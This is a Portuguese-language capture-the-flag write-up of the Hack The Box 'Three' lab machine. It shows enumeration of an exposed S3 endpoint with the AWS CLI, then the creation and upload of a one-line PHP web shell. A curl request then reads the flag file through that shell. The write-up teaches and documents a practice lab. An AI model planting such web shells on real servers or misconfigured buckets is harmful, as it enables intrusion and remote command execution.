# Three - Hack The Box

* **Plataforma:** Hack The Box (Starting Point - Tier 0)
* **Sistema Operacional:** Linux / Cloud S3
* **Dificuldade:** Muito Fácil

---

## 1. Reconhecimento e Enumeração

Após iniciar a máquina alvo, foi realizada uma verificação de subdomínios, revelando os domínios `thetoppers.htb` e `s3.thetoppers.htb` associados ao IP.

Adicionamos ambos ao arquivo `/etc/hosts` da máquina de testes:
```text
10.129.50.31 thetoppers.htb s3.thetoppers.htb
```

---

## 2. Configuração do AWS CLI e Enumeração do S3

Para interagir com o serviço de armazenamento em nuvem S3 exposto pelo alvo, configuramos credenciais genéricas:
```bash
aws configure
# Access Key ID: test
# Secret Access Key: test
# Default region name: us-east-1
# Default output format: json
```

Em seguida, listamos os buckets disponíveis utilizando o endpoint personalizado:
```bash
aws --endpoint=[http://s3.thetoppers.htb](http://s3.thetoppers.htb) s3 ls s3://thetoppers.htb
```

---

## 3. Verificação de Execução PHP e Upload de Web Shell

Identificámos que o servidor web processava ficheiros em **PHP**. Para testar, criámos e enviámos um ficheiro de teste e posteriormente uma web shell (`shell.php`) para o bucket S3:
```bash
echo '<?php system(\$_GET["cmd"]); ?>' > shell.php
aws --endpoint=[http://s3.thetoppers.htb](http://s3.thetoppers.htb) s3 cp shell.php s3://thetoppers.htb/shell.php
```

---

## 4. Exploração e Captura da Flag

Com a web shell a funcionar no servidor web, executamos um comando para ler o conteúdo da flag localizada em `/var/www/flag.txt`:
```bash
curl "[http://thetoppers.htb/shell.php?cmd=cat+/var/www/flag.txt](http://thetoppers.htb/shell.php?cmd=cat+/var/www/flag.txt)"
```

A consulta retornou a flag oficial necessária para a conclusão da máquina.
